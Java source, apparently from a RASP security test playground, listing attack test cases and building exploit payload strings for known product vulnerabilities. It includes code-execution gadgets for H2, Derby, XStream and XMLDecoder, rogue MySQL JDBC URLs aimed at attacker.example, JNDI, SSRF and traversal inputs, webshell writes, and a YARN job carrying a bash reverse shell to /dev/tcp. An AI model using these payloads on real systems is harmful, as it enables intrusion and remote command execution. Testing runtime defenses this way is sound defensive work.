package io.ohmyrasp.playground;

import static io.ohmyrasp.playground.PlaygroundSupport.jsonString;
import static io.ohmyrasp.playground.PlaygroundSupport.jsonStringField;
import static io.ohmyrasp.playground.PlaygroundSupport.valueOrDefault;

import java.util.List;
import java.util.Locale;

final class PlaygroundPayloads {
  private PlaygroundPayloads() {}

  static String testCasesJson() {
    return """
        [
          {"category":"request","name":"Scanner user agent","path":"/rasp/policy/request-scanner"},
          {"category":"request","name":"Ordinary request without User-Agent","path":"/rasp/policy/request-unusual"},
          {"category":"request","name":"XSS parameter","path":"/rasp/request?q=%3Cscript%3Ealert(1)%3C/script%3E"},
          {"category":"request","name":"Java bean classloader binding","path":"/rasp/request?class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di"},
          {"category":"request","name":"Internal service identity on control path","path":"/rasp/policy/request-internal-identity"},
          {"category":"request","name":"JWT signed with default secret","path":"/rasp/policy/request-default-jwt-secret"},
          {"category":"request","name":"JWT verification failure","path":"/rasp/policy/request-jwt-verification-failure"},
          {"category":"request","name":"Encrypted cookie with default key","path":"/rasp/policy/request-default-crypto-cookie"},
          {"category":"request","name":"Serialized client state","path":"/rasp/policy/request-serialized-client-state"},
          {"category":"request","name":"Default administrative credential","path":"/rasp/policy/request-default-credential"},
          {"category":"request","name":"Empty credential bypass flag","path":"/rasp/policy/request-empty-credential-bypass"},
          {"category":"request","name":"Setup state reset binding","path":"/rasp/policy/request-setup-state-reset"},
          {"category":"request","name":"Server-side script PUT path","path":"/rasp/policy/request-server-side-script-put"},
          {"category":"request","name":"Upload filename override traversal","path":"/rasp/policy/request-upload-filename-override"},
          {"category":"request","name":"Scheduler shell job dispatch","path":"/rasp/policy/request-scheduler-shell-job"},
          {"category":"request","name":"Debug process launch","path":"/rasp/policy/request-debug-process-launch"},
          {"category":"request","name":"Dynamic script configuration","path":"/rasp/policy/request-dynamic-script-config"},
          {"category":"request","name":"Solr DataImport script configuration","path":"/rasp/policy/request-solr-cve-2019-0193-dataimport-script"},
          {"category":"request","name":"STOMP selector expression","path":"/rasp/policy/request-spring-messaging-stomp-selector"},
          {"category":"request","name":"Druid sampler JavaScript","path":"/rasp/policy/request-druid-javascript-sampler"},
          {"category":"request","name":"Druid Kafka JAAS sampler","path":"/druid/indexer/v1/sampler?for=connect"},
          {"category":"request","name":"Gremlin Groovy script submission","path":"/rasp/policy/request-hugegraph-gremlin-script"},
          {"category":"request","name":"HugeGraph Gremlin API script submission","path":"/gremlin"},
          {"category":"request","name":"OFBiz Groovy ProgramExport","path":"/rasp/policy/request-ofbiz-groovy-programexport"},
          {"category":"request","name":"OFBiz remote decorator source","path":"/rasp/policy/request-ofbiz-remote-decorator-source"},
          {"category":"request","name":"Groovy script validation payload","path":"/rasp/policy/request-jenkins-groovy-checkscript"},
          {"category":"request","name":"Dynamic JSON script configuration","path":"/rasp/policy/request-dynamic-script-json-config"},
          {"category":"request","name":"Unomi context expression","path":"/rasp/policy/request-unomi-context-expression"},
          {"category":"request","name":"Metabase H2 init configuration","path":"/rasp/policy/request-metabase-h2-init-config"},
          {"category":"request","name":"H2 console JDBC INIT URL","path":"/rasp/policy/request-h2-console-jdbc-init"},
          {"category":"request","name":"H2 console JDBC INIT login","path":"/h2-console/login.do?driver=org.h2.Driver"},
          {"category":"request","name":"WebLogic console ShellSession handle","path":"/rasp/policy/request-weblogic-console-shellsession"},
          {"category":"request","name":"DataEase H2 datasource configuration","path":"/rasp/policy/request-dataease-h2-datasource-config"},
          {"category":"request","name":"Expression routing header","path":"/rasp/policy/request-expression-header"},
          {"category":"request","name":"Parser expression header","path":"/rasp/policy/request-expression-content-type"},
          {"category":"request","name":"JNDI lookup payload","path":"/rasp/policy/request-jndi-lookup"},
          {"category":"request","name":"H2 console JNDI driver URL","path":"/rasp/policy/request-h2-console-jndi-driver"},
          {"category":"request","name":"H2 console JNDI driver login","path":"/h2-console/login.do?driver=javax.naming.InitialContext&url=ldap%3A%2F%2F127.0.0.1%3A9%2FExploit"},
          {"category":"request","name":"Runtime expression parameter","path":"/rasp/policy/request-expression-parameter"},
          {"category":"request","name":"GeoServer WFS valueReference expression","path":"/rasp/policy/request-geoserver-wfs-valuereference"},
          {"category":"request","name":"GeoServer WFS XML valueReference expression","path":"/rasp/policy/request-geoserver-wfs-valuereference-xml"},
          {"category":"request","name":"GeoServer CQL filter SQL injection","path":"/rasp/policy/request-geoserver-cql-filter-sqli"},
          {"category":"request","name":"Delegated OGNL expression parameter","path":"/rasp/policy/request-confluence-delegated-expression"},
          {"category":"request","name":"Runtime JSON expression field","path":"/rasp/policy/request-expression-json-parameter"},
          {"category":"request","name":"Nexus REST group EL expression","path":"/rasp/policy/request-nexus-go-group-el-expression"},
          {"category":"request","name":"Nexus ExtDirect JEXL expression filter","path":"/rasp/policy/request-nexus-extdirect-jexl-expression"},
          {"category":"request","name":"OAuth response expression parameter","path":"/rasp/policy/request-oauth-expression-parameter"},
          {"category":"request","name":"JSON Patch path expression","path":"/rasp/policy/request-json-patch-expression"},
          {"category":"request","name":"Runtime expression parameter name","path":"/rasp/policy/request-expression-parameter-name"},
          {"category":"request","name":"Spring binding expression name","path":"/rasp/policy/request-spring-binding-expression-name"},
          {"category":"request","name":"Runtime expression path","path":"/rasp/policy/request-expression-path"},
          {"category":"request","name":"External XML entity payload","path":"/rasp/policy/request-xxe-payload"},
          {"category":"request","name":"Solr XML parser XXE payload","path":"/rasp/policy/request-solr-cve-2017-12629-xxe"},
          {"category":"request","name":"Typed Java binding parameter","path":"/rasp/policy/request-typed-parameter-deserialization"},
          {"category":"request","name":"Liferay JSONWS typed binding","path":"/api/jsonws/invoke"},
          {"category":"request","name":"Typed Java payload binding","path":"/rasp/policy/request-typed-payload-deserialization"},
          {"category":"request","name":"HertzBeat SnakeYAML import payload","path":"/rasp/policy/request-hertzbeat-cve-2024-42323-yaml-import"},
          {"category":"request","name":"XML polymorphic gadget payload","path":"/rasp/policy/request-xml-polymorphic-gadget"},
          {"category":"request","name":"XStream JNDI XML gadget payload","path":"/rasp/policy/request-xstream-jndi-xml-gadget"},
          {"category":"request","name":"XStream RMI XML gadget payload","path":"/rasp/policy/request-xstream-rmi-xml-gadget"},
          {"category":"request","name":"Flink log path traversal","path":"/rasp/policy/request-flink-log-path-traversal"},
          {"category":"request","name":"Runtime template parameter","path":"/rasp/policy/request-template-parameter"},
          {"category":"request","name":"Solr Velocity parameter template loader","path":"/rasp/policy/request-template-loader-enable"},
          {"category":"request","name":"Solr Velocity template parameter","path":"/rasp/policy/request-solr-cve-2019-17558-velocity-template"},
          {"category":"request","name":"Solr Velocity template loader enable","path":"/rasp/policy/request-solr-cve-2019-17558-template-loader-enable"},
          {"category":"request","name":"Jira contact Velocity template","path":"/rasp/policy/request-jira-contact-template"},
          {"category":"request","name":"Runtime JSON template parameter","path":"/rasp/policy/request-template-json-parameter"},
          {"category":"request","name":"JimuReport FreeMarker SQL template","path":"/jmreport/queryFieldBySql"},
          {"category":"request","name":"Unsafe template source path","path":"/rasp/policy/request-template-source"},
          {"category":"request","name":"Metadata classname source path","path":"/rasp/policy/request-coldfusion-metadata-class-source"},
          {"category":"request","name":"Locale source traversal","path":"/rasp/policy/request-locale-source-traversal"},
          {"category":"request","name":"Remote content streaming","path":"/rasp/policy/request-remote-content-stream"},
          {"category":"request","name":"Solr RemoteStreaming config enable","path":"/rasp/policy/request-solr-remotestreaming-config-enable"},
          {"category":"request","name":"Solr RemoteStreaming file read","path":"/rasp/policy/request-solr-remotestreaming-file-read"},
          {"category":"request","name":"Remote import to script target","path":"/rasp/policy/request-remote-import-script-write"},
          {"category":"request","name":"Repository persistence to webroot","path":"/rasp/policy/request-repository-webroot-write"},
          {"category":"request","name":"Plot command injection","path":"/rasp/policy/request-plot-command-injection"},
          {"category":"request","name":"OpenTSDB key plot command injection","path":"/rasp/policy/request-opentsdb-key-plot-command-injection"},
          {"category":"request","name":"JSON sort SQL injection","path":"/rasp/policy/request-sql-sort-injection"},
          {"category":"request","name":"GraphQL SQL identifier injection","path":"/rasp/policy/request-skywalking-graphql-sql-identifier"},
          {"category":"request","name":"Remote job submission","path":"/rasp/policy/remote-job-submission"},
          {"category":"request","name":"Hadoop YARN command submission","path":"/rasp/policy/remote-hadoop-yarn-command-submission"},
          {"category":"request","name":"Internal forward to control path","path":"/rasp/policy/request-internal-forward"},
          {"category":"request","name":"Path normalization confusion","path":"/rasp/policy/request-path-confusion"},
          {"category":"request","name":"DataEase geo whitelist traversal","path":"/geo/../dataease/de2api/datasource/types"},
          {"category":"request","name":"Dot-segment auth path confusion","path":"/rasp/policy/request-path-confusion?uri=/./admin"},
          {"category":"request","name":"Nexus encoded slash path traversal","path":"/rasp/policy/request-path-confusion?uri=/%252F%252F%252F%252F%252F%252F%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd"},
          {"category":"request","name":"Elasticsearch MVEL search script","path":"/rasp/policy/request-elasticsearch-cve-2014-3120-search-script"},
          {"category":"request","name":"Elasticsearch Groovy search script","path":"/rasp/policy/request-elasticsearch-cve-2015-1427-search-script"},
          {"category":"request","name":"Elasticsearch plugin path traversal","path":"/rasp/policy/request-path-confusion?uri=/_plugin/head/../../../../../../../../../etc/passwd"},
          {"category":"request","name":"Elasticsearch snapshot path traversal","path":"/rasp/policy/request-path-confusion?uri=/_snapshot/test/backdata%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd"},
          {"category":"request","name":"Decoded internal web resource","path":"/rasp/policy/request-internal-resource"},
          {"category":"request","name":"Forged servlet include attribute","path":"/rasp/policy/request-forged-include-attribute"},
          {"category":"request","name":"Tomcat Ghostcat AJP include attributes","path":"/rasp/policy/request-tomcat-cve-2020-1938-ajp-include"},
          {"category":"request","name":"Control-character path confusion","path":"/rasp/policy/request-path-confusion?uri=/admin/%250atest"},
          {"category":"request","name":"Jetty lenient hex path confusion","path":"/rasp/policy/request-path-confusion?uri=/setup/setup-s/%252%3E%252%3E/%252%3E%252%3E/user-create.jsp"},
          {"category":"request","name":"Overlong UTF-8 path confusion","path":"/rasp/policy/request-path-confusion?uri=/theme/META-INF/%25c0%25ae%25c0%25ae/%25c0%25ae%25c0%25ae/%25c0%25ae%25c0%25ae/etc/passwd"},
          {"category":"request","name":"Spring Jetty ghost-bits path confusion","path":"/rasp/policy/request-spring-jetty-ghostbits-path-confusion"},
          {"category":"request","name":"Spring CVE-2025-41242 ghost-bits traversal","path":"/rasp/policy/request-spring-cve-2025-41242-ghostbits-path-traversal"},

          {"category":"command","name":"Command user input","path":"/rasp/command?cmd=sh&arg=-c&arg=cat%20/etc/passwd%3B%20id"},
          {"category":"command","name":"Print a file command example","path":"/rasp/command/common"},
          {"category":"command","name":"Command syntax error","path":"/rasp/command/error"},
          {"category":"command","name":"Print a network command example","path":"/rasp/command/dnslog"},
          {"category":"command","name":"Reflective command execution","path":"/rasp/command/reflect"},
          {"category":"command","name":"Configured executable listener","path":"/rasp/policy/command-config-listener"},
          {"category":"command","name":"Solr RunExecutableListener command","path":"/rasp/policy/command-solr-cve-2017-12629-runexecutable"},
          {"category":"command","name":"Config-injected command launcher","path":"/rasp/policy/command-config-injection"},
          {"category":"command","name":"RocketMQ filter server command launcher","path":"/rasp/policy/command-rocketmq-cve-2023-33246-filterserver"},

          {"category":"file","name":"Sensitive file read","path":"/rasp/file/read?path=/etc/passwd"},
          {"category":"file","name":"Hardcoded sensitive file read","path":"/rasp/file/read-sensitive"},
          {"category":"file","name":"Read outside application","path":"/rasp/file/read-outside"},
          {"category":"file","name":"Script file write","path":"/rasp/file/write?path=/usr/local/tomcat/webapps/ROOT/shell.jsp"},
          {"category":"file","name":"Reflective script file write","path":"/rasp/file/write-reflect"},
          {"category":"file","name":"Config path file write","path":"/rasp/policy/write-config-path"},
          {"category":"file","name":"RocketMQ NameServer config path write","path":"/rasp/policy/write-rocketmq-cve-2023-37582-config-path"},
          {"category":"file","name":"Generated interpreter script write","path":"/rasp/policy/write-generated-script?payload=%5B0%3Asystem%28%27touch%20%2Ftmp%2Fsuccess%27%29%5D"},
          {"category":"file","name":"OpenTSDB generated key script write","path":"/rasp/policy/write-generated-script-key"},
          {"category":"file","name":"File delete","path":"/rasp/file/delete"},

          {"category":"directory","name":"Directory listing","path":"/rasp/directory?path=/etc"},
          {"category":"directory","name":"Root directory listing","path":"/rasp/directory/root"},
          {"category":"directory","name":"Reflective directory listing policy","path":"/rasp/policy/directory-reflect"},

          {"category":"network","name":"SSRF metadata","path":"/rasp/ssrf?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"},
          {"category":"network","name":"DNS callback","path":"/rasp/dns?host=probe.dnslog.cn"},
          {"category":"network","name":"SSRF user input policy","path":"/rasp/policy/ssrf-userinput?url=http%3A%2F%2F127.0.0.1%2Fadmin"},
          {"category":"network","name":"GeoServer TestWfsPost SSRF relay","path":"/rasp/policy/ssrf-geoserver-testwfspost?url=http%3A%2F%2Finteral%2Fgeoserver%2F..%2F&body=testtest&username=admin&password=admin"},
          {"category":"network","name":"WebLogic UDDI Explorer SSRF relay","path":"/uddiexplorer/SearchPublicRegistries.jsp?operator=http%3A%2F%2F172.19.0.2%3A6379%2Ftest%250D%250A%250D%250Aconfig%2520set%2520dir%2520%2Fetc%2F%250D%250Asave"},
          {"category":"network","name":"SSRF common callback policy","path":"/rasp/policy/ssrf-common"},
          {"category":"network","name":"SSRF protocol policy","path":"/rasp/policy/ssrf-protocol"},
          {"category":"network","name":"SSRF obfuscated localhost policy","path":"/rasp/policy/ssrf-obfuscate"},
          {"category":"java","name":"Remote classloader codebase","path":"/rasp/classloader/url?codebase=http%3A%2F%2Fattacker.example%2Fevil.jar"},
          {"category":"java","name":"RMIClassLoader remote codebase","path":"/rasp/classloader/rmi-codebase?codebase=http%3A%2F%2Fattacker.example%2FExploit"},
          {"category":"java","name":"Remote Spring XML config","path":"/rasp/spring/config?config=http%3A%2F%2F127.0.0.1%3A9%2Fpoc.xml"},
          {"category":"java","name":"JMX remote config invocation","path":"/rasp/jmx/invoke"},
          {"category":"java","name":"ActiveMQ Jolokia brokerConfig invocation","path":"/api/jolokia/"},
          {"category":"java","name":"JMX script file write invocation","path":"/rasp/jmx/write"},

          {"category":"jndi","name":"JNDI LDAP lookup","path":"/rasp/jndi?name=ldap%3A%2F%2F127.0.0.1%3A1389%2Fa"},
          {"category":"jndi","name":"JAAS JNDI login config","path":"/rasp/jaas/config?provider=ldap%3A%2F%2Fjava-chains%3A50389%2Fx"},

          {"category":"sql","name":"SQL injection","path":"/rasp/sql?value=%27%20OR%20%271%27%3D%271"},
          {"category":"sql","name":"SQL exception policy","path":"/rasp/policy/sql-exception"},
          {"category":"sql","name":"SQL policy rule","path":"/rasp/policy/sql-policy"},
          {"category":"sql","name":"SQL regex policy","path":"/rasp/policy/sql-regex"},
          {"category":"sql","name":"H2 executable alias","path":"/rasp/h2/sql"},
          {"category":"sql","name":"H2 console executable query","path":"/h2-console/query.do"},
          {"category":"sql","name":"H2 JDBC INIT execution","path":"/rasp/h2/jdbc-init"},
          {"category":"sql","name":"Derby Java routine code loading","path":"/rasp/policy/sql-derby-code"},
          {"category":"sql","name":"Nacos Derby ops Java code loading","path":"/nacos/v1/cs/ops/derby"},
          {"category":"sql","name":"MySQL rogue JDBC deserialization","path":"/rasp/jdbc/mysql"},
          {"category":"sql","name":"Linkis MySQL datasource connect","path":"/api/rest_j/v1/data-source-manager/op/connect/json"},

          {"category":"java","name":"Deserialization","path":"/rasp/deserialize"},
          {"category":"java","name":"Deserialization gadget family","path":"/rasp/policy/deserialization-gadget"},
          {"category":"java","name":"Cluster message deserialization","path":"/rasp/policy/deserialization-cluster-message"},
          {"category":"java","name":"Logging socket deserialization","path":"/rasp/policy/deserialization-logging-message"},
          {"category":"java","name":"WebFlow client state deserialization","path":"/rasp/policy/deserialization-webflow-state"},
          {"category":"java","name":"CAS WebFlow execution state","path":"/cas/login"},
          {"category":"java","name":"RMI transport deserialization","path":"/rasp/policy/deserialization-rmi-transport"},
          {"category":"java","name":"Neo4j Shell setSessionVariable deserialization","path":"/neo4j-shell/setSessionVariable?gadget=org.mozilla.javascript.NativeJavaObject"},
          {"category":"java","name":"Remoting transport deserialization","path":"/rasp/policy/deserialization-remoting-transport"},
          {"category":"java","name":"WebLogic T3 JRMPClient deserialization","path":"/rasp/policy/deserialization-weblogic-cve-2018-2628-t3-jrmpclient"},
          {"category":"java","name":"WebLogic IIOP JNDI deserialization","path":"/rasp/policy/deserialization-weblogic-cve-2023-21839-iiop-jndi"},
          {"category":"java","name":"JMS ObjectMessage deserialization","path":"/rasp/policy/deserialization-jms-object-message"},
          {"category":"java","name":"SignedObject CLI deserialization","path":"/rasp/policy/deserialization-signed-object"},
          {"category":"java","name":"File-backed session deserialization","path":"/rasp/policy/deserialization-session-file?id=.deserialize"},
          {"category":"java","name":"OpenWire type declaration","path":"/rasp/policy/deserialization-protocol-class"},
          {"category":"java","name":"Spring HTTP Invoker deserialization","path":"/rasp/policy/deserialization-http-invoker"},
          {"category":"java","name":"HTTP ObjectInputStream body","path":"/rasp/policy/deserialization-http-object-stream"},
          {"category":"java","name":"JBoss ReadOnlyAccessFilter deserialization","path":"/invoker/readonly"},
          {"category":"java","name":"JBoss JMXInvokerServlet deserialization","path":"/invoker/JMXInvokerServlet"},
          {"category":"java","name":"JBossMQ HTTPIL deserialization","path":"/jbossmq-httpil/HTTPServerILServlet"},
          {"category":"java","name":"Hessian dangerous type resolution","path":"/rasp/policy/deserialization-hessian-type"},
          {"category":"java","name":"XML-RPC serialized value","path":"/rasp/policy/deserialization-xmlrpc-serialized"},
          {"category":"java","name":"RMI Registry remote bind","path":"/rasp/policy/deserialization-rmi-registry-bind"},
          {"category":"java","name":"RMI Registry UnicastRef bind bypass","path":"/rasp/policy/deserialization-rmi-registry-bind-bypass"},
          {"category":"java","name":"ColdFusion AMF deserialization","path":"/flex2gateway/amf"},
          {"category":"java","name":"Polymorphic deserialization type","path":"/rasp/deserialize/polymorphic?parser=fastjson&type=com.sun.rowset.JdbcRowSetImpl"},
          {"category":"java","name":"Fastjson autoType JdbcRowSetImpl","path":"/fastjson"},
          {"category":"java","name":"Jackson wrapper-array TemplatesImpl","path":"/exploit"},
          {"category":"java","name":"SnakeYAML H2 JDBC constructor","path":"/rasp/deserialize/polymorphic?parser=snakeyaml&type=org.h2.jdbc.JdbcConnection"},
          {"category":"java","name":"XMLDecoder runtime object graph","path":"/rasp/xml/decoder"},
          {"category":"java","name":"XMLDecoder script writer object graph","path":"/rasp/xml/decoder-webshell"},
          {"category":"java","name":"WebLogic WorkContext XMLDecoder object graph","path":"/wls-wsat/CoordinatorPortType"},

          {"category":"xml","name":"XXE file entity","path":"/rasp/xxe?entity=file%3A%2F%2F%2Fetc%2Fpasswd"},
          {"category":"xml","name":"XXE protocol policy","path":"/rasp/policy/xxe-protocol"},
          {"category":"xml","name":"XXE file detector","path":"/rasp/policy/xxe-file"},
          {"category":"xml","name":"XOP attachment file reference","path":"/rasp/policy/xml-attachment?href=file%3A%2F%2F%2Fetc%2Fhosts"},

          {"category":"read","name":"Remote file read policy","path":"/rasp/policy/read-http?file=http%3A%2F%2F127.0.0.1%2Finternal"},
          {"category":"read","name":"Unwanted file read policy","path":"/rasp/policy/read-unwanted?file=file%3A%2F%2F%2Fetc%2Fpasswd"},
          {"category":"read","name":"Jenkins CLI args4j @file expansion","path":"/rasp/policy/argument-file-expansion?arg=help&arg=1&arg=%40/proc/self/environ"},

          {"category":"include","name":"Include user input policy","path":"/rasp/policy/include-userinput?file=/etc/passwd"},
          {"category":"include","name":"Include protocol policy","path":"/rasp/policy/include-protocol"},

          {"category":"upload","name":"Multipart script upload","path":"/rasp/policy/upload-script"},
          {"category":"upload","name":"Multipart expression filename","path":"/rasp/policy/upload-expression-filename"},
          {"category":"upload","name":"Multipart filename traversal","path":"/rasp/policy/upload-traversal"},
          {"category":"upload","name":"Multipart HTML upload","path":"/rasp/policy/upload-html"},
          {"category":"upload","name":"Executable upload","path":"/rasp/policy/upload-exe"},
          {"category":"upload","name":"Java plugin archive upload","path":"/rasp/policy/plugin-upload"},
          {"category":"upload","name":"WebLogic WS Test Page JSP upload","path":"/ws_utc/resources/setting/keystore?filename=shell.jsp"},
          {"category":"upload","name":"WebDAV upload rename","path":"/rasp/policy/webdav"},
          {"category":"upload","name":"WebDAV unsafe file destination","path":"/rasp/policy/webdav-unsafe-destination"},
          {"category":"upload","name":"Dangerous rename","path":"/rasp/policy/rename"},
          {"category":"upload","name":"Dangerous hard link","path":"/rasp/policy/link"},

          {"category":"archive","name":"Zip Slip extraction","path":"/rasp/archive?entry=../escaped/archive.txt"},
          {"category":"archive","name":"kkFileView ZipSlip preview","path":"/onlinePreview?url=aHR0cDovL2F0dGFja2VyLmV4YW1wbGUvdGVzdC56aXA="},

          {"category":"expression","name":"OGNL blacklist","path":"/rasp/policy/ognl"},
          {"category":"expression","name":"OGNL length limit","path":"/rasp/policy/ognl-length"},
          {"category":"expression","name":"Spring SpEL runtime execution","path":"/rasp/spel?expr=T(java.lang.Runtime).getRuntime().exec('id')"},
          {"category":"expression","name":"Commons JEXL runtime execution","path":"/rasp/policy/jexl-runtime"},
          {"category":"expression","name":"Unified EL runtime execution","path":"/rasp/policy/el-runtime"},
          {"category":"expression","name":"Embedded JavaScript runtime execution","path":"/rasp/policy/javascript-runtime"},
          {"category":"expression","name":"Jiffle map algebra runtime execution","path":"/rasp/policy/jiffle-runtime"},
          {"category":"expression","name":"GeoServer WMS Jiffle WPS execution","path":"/geoserver/wms"},
          {"category":"expression","name":"JSR-223 script runtime execution","path":"/rasp/script/jsr223?script=java.lang.Runtime.getRuntime().exec('id')"},
          {"category":"expression","name":"Script command stack execution","path":"/rasp/policy/script-command-stack"},
          {"category":"expression","name":"XPath runtime execution","path":"/rasp/xpath?expr=exec(java.lang.Runtime.getRuntime(),'touch%20/tmp/success')"},
          {"category":"expression","name":"Commons JXPath runtime execution","path":"/rasp/jxpath?expr=exec(java.lang.Runtime.getRuntime(),'touch%20/tmp/success')"},
          {"category":"expression","name":"Dynamic Java compile runtime execution","path":"/rasp/java/compile"},
          {"category":"expression","name":"Velocity template runtime execution","path":"/rasp/template/velocity"},
          {"category":"expression","name":"Dynamic eval policy","path":"/rasp/policy/eval"},

          {"category":"native","name":"Native library load policy","path":"/rasp/policy/loadlib"},

          {"category":"response","name":"Response PII leak","path":"/rasp/policy/response"},
          {"category":"response","name":"Reflected XSS response","path":"/rasp/policy/xss-echo?q=%3Cscript%3Ealert(1)%3C/script%3E"},

          {"category":"webshell","name":"Webshell eval","path":"/rasp/policy/webshell-eval?code=system('id')"},
          {"category":"webshell","name":"Webshell command","path":"/rasp/policy/webshell-command?cmd=sh%20-c%20id"},
          {"category":"webshell","name":"Webshell file write","path":"/rasp/policy/webshell-file?file=shell.jsp&content=%3C%25%20out.println(1)%3B%20%25%3E"},
          {"category":"webshell","name":"Webshell callable","path":"/rasp/policy/webshell-callable"},
          {"category":"webshell","name":"Webshell LD_PRELOAD","path":"/rasp/policy/webshell-ld"}
        ]
        """;
  }

  static String environmentsJson() {
    return """
        [
          {"id":"tomcat9-baseline","label":"Tomcat 9 baseline","kind":"baseline","port":18080},
          {"id":"tomcat9-protected","label":"Tomcat 9 protected","kind":"protected","port":18081},
          {"id":"tomcat10-baseline","label":"Tomcat 10 baseline","kind":"baseline","port":18082},
          {"id":"tomcat10-protected","label":"Tomcat 10 protected","kind":"protected","port":18083},
          {"id":"tomcat11-baseline","label":"Tomcat 11 baseline","kind":"baseline","port":18084},
          {"id":"tomcat11-protected","label":"Tomcat 11 protected","kind":"protected","port":18085}
        ]
        """;
  }

  static String derbyCodeLoadingSql() {
    return """
        CALL SYSCS_UTIL.SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE('values cast(X''504b0304'' as blob)', '/tmp/payload', ',', '"', 'UTF-8', '/tmp/payload.jar')
        CALL SQLJ.INSTALL_JAR('/tmp/payload.jar', 'NACOS.PAYLOAD', 0)
        CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath', 'NACOS.PAYLOAD')
        CREATE FUNCTION S_EXAMPLE(PARAM VARCHAR(2000)) RETURNS VARCHAR(2000)
          PARAMETER STYLE JAVA NO SQL LANGUAGE JAVA EXTERNAL NAME 'Exec.exec'
        """;
  }

  static String h2PayloadSql() {
    return """
        CREATE ALIAS OHMYRASP_SHELL AS $$
        String shell(String cmd) throws java.io.IOException {
          java.lang.Runtime.getRuntime().exec(cmd);
          return cmd;
        }
        $$
        """;
  }

  static String h2JdbcInitUrl() {
    return "jdbc:h2:mem:ohmyrasp_h2_init;INIT=" + h2PayloadSql().replace(";", "\\;");
  }

  static boolean h2ConsoleJndiDriver(String driver) {
    String normalized =
        driver == null ? "" : driver.trim().replace('/', '.').toLowerCase(java.util.Locale.ROOT);
    return normalized.equals("javax.naming.initialcontext")
        || normalized.equals("javax.naming.ldap.initialldapcontext")
        || normalized.startsWith("com.sun.jndi.");
  }

  static String mysqlRogueJdbcUrl() {
    return "jdbc:mysql://attacker.example:3308/test?autoDeserialize=true&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor";
  }

  static String linkisDatasourceParams() {
    return "{\"autoDeserialize\":\"true\",\"statementInterceptors\":\"com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor\",\"useSSL\":\"false\",\"maxAllowedPacket\":\"16777216\"}";
  }

  static String linkisMysqlJdbcUrl(String host, String port, String params) {
    return "jdbc:mysql://"
        + valueOrDefault(host, "attacker.example")
        + ":"
        + valueOrDefault(port, "3308")
        + "/?autoDeserialize="
        + jsonStringField(params, "autoDeserialize", "true")
        + "&statementInterceptors="
        + jsonStringField(
            params,
            "statementInterceptors",
            "com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor")
        + "&useSSL="
        + jsonStringField(params, "useSSL", "false")
        + "&maxAllowedPacket="
        + jsonStringField(params, "maxAllowedPacket", "16777216");
  }

  static String strutsXmlPolymorphicGadgetBody() {
    return """
        <map>
          <entry>
            <jdk.nashorn.internal.objects.NativeString>
              <value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data">
                <dataHandler>
                  <dataSource class="com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource">
                    <is class="javax.crypto.CipherInputStream">
                      <cipher class="javax.crypto.NullCipher">
                        <serviceIterator class="javax.imageio.spi.FilterIterator">
                          <next class="java.lang.ProcessBuilder">
                            <command>
                              <string>touch</string>
                              <string>/tmp/success</string>
                            </command>
                          </next>
                        </serviceIterator>
                      </cipher>
                    </is>
                  </dataSource>
                </dataHandler>
              </value>
            </jdk.nashorn.internal.objects.NativeString>
          </entry>
        </map>
        """;
  }

  static String dangerousJavaSource() {
    return """
        public class OhMyRaspDynamic {
          static {
            try {
              java.lang.Runtime.getRuntime().exec("id");
            } catch (Exception ignored) {
            }
          }
        }
        """;
  }

  static String geoserverJifflePayload() {
    return "dest = y() - 500; // */ public class Double { static { "
        + "java.lang.Runtime.getRuntime().exec(\"id\"); } } /**";
  }

  static String xmlDecoderProcessPayload() {
    return """
        <java version="1.4.0" class="java.beans.XMLDecoder">
          <object class="java.lang.ProcessBuilder">
            <array class="java.lang.String" length="3">
              <void index="0"><string>sh</string></void>
              <void index="1"><string>-c</string></void>
              <void index="2"><string>id</string></void>
            </array>
            <void method="start"/>
          </object>
        </java>
        """;
  }

  static String xmlDecoderWebshellPayload() {
    return """
        <java version="1.4.0" class="java.beans.XMLDecoder">
          <object class="java.io.PrintWriter">
            <string>/tmp/ohmyrasp-xml.jsp</string>
            <void method="println">
              <string>&lt;% out.println(1); %&gt;</string>
            </void>
            <void method="close"/>
          </object>
        </java>
        """;
  }

  static String remoteJobDescriptor() {
    return """
        {
          "action": "CreateSubmissionRequest",
          "appResource": "https://example.com/jobs/Exploit.jar",
          "mainClass": "Exploit",
          "sparkProperties": {
            "spark.jars": "https://example.com/jobs/Exploit.jar"
          }
        }
        """;
  }

  static String hadoopYarnJobDescriptor() {
    return """
        {
          "application-id": "application_1670000000000_0001",
          "application-name": "get-shell",
          "am-container-spec": {
            "commands": {
              "command": "/bin/bash -i >& /dev/tcp/192.0.2.1/9999 0>&1"
            }
          },
          "application-type": "YARN"
        }
        """;
  }

  static String kafkaJndiLoginModuleConfig() {
    return "com.sun.security.auth.module.JndiLoginModule required "
        + "user.provider.url=\"ldap://java-chains:50389/x\" "
        + "useFirstPass=\"true\" serviceName=\"x\" debug=\"true\" group.provider.url=\"xxx\";";
  }

  static String druidKafkaSamplerBody(String config) {
    return """
        {
          "type": "kafka",
          "spec": {
            "type": "kafka",
            "ioConfig": {
              "type": "kafka",
              "consumerProperties": {
                "bootstrap.servers": "127.0.0.1:6666",
                "sasl.mechanism": "SCRAM-SHA-256",
                "security.protocol": "SASL_SSL",
                "sasl.jaas.config": "%s"
              },
              "topic": "test",
              "useEarliestOffset": true
            }
          }
        }
        """
        .formatted(jsonString(config));
  }

  static String linkisDatasourceConnectBody() {
    return """
        {
          "dataSourceName": "evil",
          "dataSourceTypeId": 1,
          "createSystem": "Linkis",
          "connectParams": {
            "host": "attacker.example",
            "port": "3308",
            "username": "dd14fff",
            "password": "x",
            "params": "%s"
          }
        }
        """
        .formatted(jsonString(linkisDatasourceParams()));
  }

  static String metabaseSetupValidateBody() {
    String init =
        "CREATE TRIGGER shell3 BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\n"
            + "java.lang.Runtime.getRuntime().exec('touch /tmp/success')\n$$";
    String escapedInit = jsonString(init).replace("\n", "\\n");
